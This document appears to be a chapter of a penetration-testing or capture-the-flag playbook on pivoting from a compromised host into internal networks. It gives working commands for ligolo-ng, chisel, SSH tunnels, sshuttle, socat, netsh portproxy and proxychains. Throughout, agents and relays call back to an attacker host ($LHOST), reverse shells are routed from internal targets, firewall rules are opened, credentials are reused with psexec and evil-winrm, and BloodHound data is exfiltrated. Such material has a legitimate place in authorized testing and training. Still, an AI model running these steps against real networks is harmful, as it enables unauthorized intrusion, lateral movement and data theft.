# 08 — Pivoting & Internal Networks

When a compromised host has a second network interface, internal routes, or can reach hosts you cannot, pivot through it.

---

## 1. Recognize the Pivot Opportunity

On a Linux shell:

```bash
ip a
ip route
arp -a
cat /etc/hosts
ss -tunp
cat /etc/resolv.conf
```

On a Windows shell:

```cmd
ipconfig /all
route print
arp -a
type C:\Windows\System32\drivers\etc\hosts
netstat -ano
```

You are looking for: additional NICs with private IPs (e.g., `172.16.0.0/24`, `10.10.10.0/24`, `192.168.56.0/24`), a different DNS server, hosts in `/etc/hosts`, or shares pointing at internal names. That host is your pivot.

---

## 2. ligolo-ng (Recommended — TUN-based, Full Nmap)

ligolo-ng creates a TUN interface on Kali, so tools work as if the internal network were local (SYN scans, ping, proxies, reverse shells).

### Attacker setup (Kali)

```bash
# Download proxy + agents from https://github.com/nicocha30/ligolo-ng/releases/latest
# Linux proxy binary and Linux/Windows agent binaries

# Create the TUN interface (once per boot/session)
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up

# Start proxy (listens on 11601 with a self-signed cert)
./proxy -selfcert
```

### Run the agent on the pivot

```bash
# Linux pivot
chmod +x agent
./agent -connect $LHOST:11601 -ignore-cert

# Windows pivot
agent.exe -connect LHOST:11601 -ignore-cert
```

### In the proxy console

```
session                       # choose the agent session
ifconfig                      # see the agent's networks
autoroute                     # v0.6+: auto-add routes (else use the route command below)
start                         # start the tunnel (older versions) 

# Older versions: add the internal route manually on Kali
# sudo ip route add 172.16.0.0/24 dev ligolo
```

Now scan the internal network directly from Kali:

```bash
sudo nmap -Pn -p 88,389,445,3389,5985 172.16.0.x -oN internal-scan.nmap
nxc smb 172.16.0.x -u $U -p $P -d $DOMAIN
```

### Reverse shells FROM internal hosts

Internal targets usually cannot reach `$LHOST` directly, but they can reach the pivot. In the ligolo proxy console:

```
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
listener_list
```

Then on the internal target use the **pivot's internal IP** as the callback IP (payload connects to pivot:4444 → forwarded to your Kali:4444 where your listener waits). Remove with `listener_rm --id <id>`. Check `help` for your exact version's syntax.

---

## 3. Chisel (SOCKS5 or Port Forward over HTTP)

### Attacker (server)

```bash
chisel server -p 8080 --reverse
```

### Pivot (client)

```bash
# SOCKS5 proxy on attacker at 127.0.0.1:1080
./chisel client LHOST:8080 R:socks

# Remote port forward: expose internal 3389 on attacker 127.0.0.1:3389
./chisel client LHOST:8080 R:3389:172.16.0.10:3389

# Expose internal web on attacker 127.0.0.1:8081
./chisel client LHOST:8080 R:8081:172.16.0.20:80
```

Windows binary: `chisel.exe client LHOST:8080 R:socks`.

Use the proxy through Proxychains (see below) or connect directly to the forwarded ports (`xfreerdp /v:127.0.0.1:3389 ...`).

---

## 4. SSH Tunnels & sshuttle

Works when you have SSH credentials/keys on the pivot (or any SSH-enabled host with access).

```bash
# Dynamic SOCKS5 proxy on 127.0.0.1:1080
ssh -i id_rsa -D 1080 -N -f $U@$TARGET
# then proxychains4 ... (socks5 127.0.0.1 1080)

# Local port forward: attacker 127.0.0.1:8080 -> internal 172.16.0.20:80
ssh -i id_rsa -L 127.0.0.1:8080:172.16.0.20:80 -N $U@$TARGET

# Remote port forward: pivot 0.0.0.0:4444 -> attacker 127.0.0.1:4444
# (for reverse shells from internal hosts: target connects to PIVOT_IP:4444)
ssh -i id_rsa -R 0.0.0.0:4444:127.0.0.1:4444 -N $U@$TARGET
# (may need GatewayPorts yes in sshd_config for 0.0.0.0 bind; otherwise it binds pivot loopback only —
#  combine with another local forward or use ligolo/chisel)

# ProxyJump through multiple hosts
ssh -J $U@$TARGET $U2@172.16.0.10
```

### sshuttle (VPN-like, no root on pivot, needs sudo locally)

```bash
sudo sshuttle -r $U@$TARGET 172.16.0.0/24
# Or route everything except local network
sudo sshuttle -r $U@$TARGET 172.16.0.0/24 10.10.10.0/24
```

Now use normal tools against `172.16.0.x` directly.

### socat relays (single-port forward without SSH)

When you only have command execution on the pivot and no SSH/agent yet, `socat` forwards individual ports:

```bash
# On the pivot: expose internal 172.16.0.20:80 on pivot 0.0.0.0:8080
socat TCP-LISTEN:8080,reuseaddr,fork TCP:172.16.0.20:80

# On the pivot: relay reverse shells from internal hosts to your Kali listener
# (internal target connects to PIVOT_IP:4444 -> forwarded to LHOST:4444)
socat TCP-LISTEN:4444,reuseaddr,fork TCP:$LHOST:4444
```

Upload a static `socat` binary if the pivot does not have it (`apt-get download socat` is not enough on the target; carry a static build or use `ligolo-ng`/`chisel`). For a Windows pivot, use `netsh portproxy` (section 6) or `chisel.exe`.

---

## 5. Proxychains

Configure `/etc/proxychains4.conf` (or `~/proxychains.conf`):

```ini
dynamic_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
# socks5 127.0.0.1 1081   # second pivot for chaining
```

Run commands through the proxy:

```bash
# Nmap through SOCKS: use -sT (connect scan), -Pn, -n; SYN scans and ICMP don't work over SOCKS
proxychains4 -q nmap -sT -Pn -n -p 22,80,88,389,445,3389,5985 --open 172.16.0.10

# Any TCP tool
proxychains4 -q nxc smb 172.16.0.10 -u $U -p $P -d $DOMAIN
proxychains4 -q evil-winrm -i 172.16.0.10 -u $U -p $P
proxychains4 -q xfreerdp /v:172.16.0.10 /u:$U /p:"$P" /cert:ignore
proxychains4 -q impacket-psexec "$DOMAIN/$U:$P@172.16.0.10"
proxychains4 -q ssh $U@172.16.0.10
```

Limits: UDP doesn't work through SOCKS; nmap `-sS`, `-O`, `-A`, ping, `-sU` won't work. Use `-sT -Pn -n` and TCP-only scans. For full Nmap functionality, use ligolo-ng.

---

## 6. Windows Pivot: netsh portproxy

No extra tools needed on a Windows pivot you already administer:

```cmd
:: Forward pivot:8080 -> internal 172.16.0.20:80
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.0.20

:: Allow the port through Windows Firewall
netsh advfirewall firewall add rule name="pivot8080" dir=in action=allow protocol=TCP localport=8080

:: List / delete rules later
netsh interface portproxy show all
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
netsh advfirewall firewall delete rule name="pivot8080"
```

Then access `http://PIVOT_IP:8080` from Kali. For reverse shells, run a listener on Kali, forward a port on the pivot to `LHOST:4444`? `portproxy` connects from the pivot to `LHOST` when someone hits `PIVOT_IP:4444`:

```cmd
netsh interface portproxy add v4tov4 listenport=4444 listenaddress=0.0.0.0 connectport=4444 connectaddress=LHOST
netsh advfirewall firewall add rule name="pivot4444" dir=in action=allow protocol=TCP localport=4444
```

Windows internal hosts can now connect to `PIVOT_IP:4444` → forwarded to your Kali listener.

**Better on Windows:** upload `agent.exe` (ligolo-ng) or `chisel.exe` and use the SOCKS approach.

---

## 7. Internal Recon Workflow

1. **Enumerate the pivot host:** interfaces, routes, ARP, hosts, DNS, open ports, credentials, SSH keys, cached creds.
2. **Map the internal network:**
   - With ligolo/sshuttle (L3 tunnel):
     ```bash
     sudo nmap -sn 172.16.0.0/24 -oN internal-hosts.nmap
     sudo nmap -Pn -p 22,80,88,135,139,389,443,445,636,1433,2049,3306,3389,5432,5985,6379 172.16.0.10 -sV -oN internal-services.nmap
     ```
   - Through SOCKS (Proxychains): scan hosts individually with `-sT -Pn -n`:
     ```bash
     proxychains4 -q nmap -sT -Pn -n -p 88,389,445,3389,5985 --open 172.16.0.0/24 -oN internal-ports.nmap
     ```
3. **Add internal hostnames to `/etc/hosts`** (e.g., `172.16.0.10 dc.internal.htb`).
4. **Reuse credentials** found on the pivot against internal hosts (SMB, WinRM, RDP, LDAP, MSSQL).
5. **If internal target is AD** → collect BloodHound via the tunnel (`proxychains4 -q bloodhound-python ...` or run SharpHound on the pivot and exfil the ZIP).
6. **Serve payloads to internal hosts:**
   - If internal hosts can reach the pivot, host files on the pivot (`python3 -m http.server` on pivot, or `chisel`/SSH forward of an attacker HTTP server).
   - In ligolo, reverse shells/HTTP callbacks can use `listener_add`; use the pivot's internal IP in payloads.
7. **Chain a second pivot** if you land on another dual-homed host (new ligolo agent/session, new chisel SOCKS port, or multiple Proxychains entries in order).

---

## 8. Pivoting Decision Guide

| Situation | Best Tool |
|---|---|
| Need full Nmap/ping/UDP/tools on internal LAN | **ligolo-ng** |
| Only HTTP(S) egress from pivot, need SOCKS | **chisel** (`R:socks`) |
| Have SSH creds on the pivot | **ssh -D** / **sshuttle** / **ssh -L/-R** |
| Windows pivot, already admin, need one forwarded port | **netsh portproxy** |
| Quick TCP scan through an existing SOCKS | **proxychains4 + nmap -sT -Pn -n** |
| Internal target must call back to Kali | ligolo `listener_add`, chisel reverse forward, SSH `-R`, or netsh portproxy to `LHOST` |
| Multiple layers | ligolo multiple sessions, chisel chain, Proxychains with multiple proxies, SSH ProxyJump |

---

## 9. Pivoting Checklist

- [ ] Identified all interfaces/routes/hosts on the pivot host
- [ ] Chosen pivot method (ligolo preferred)
- [ ] Internal hosts discovered and key ports scanned
- [ ] Internal hostnames added to `/etc/hosts`
- [ ] Credentials reused to authenticate to internal hosts
- [ ] Callback path for reverse shells from internal hosts tested (`listener_add`/portproxy/`-R`)
- [ ] Second-level pivot planned if needed
- [ ] Notes updated with internal network map
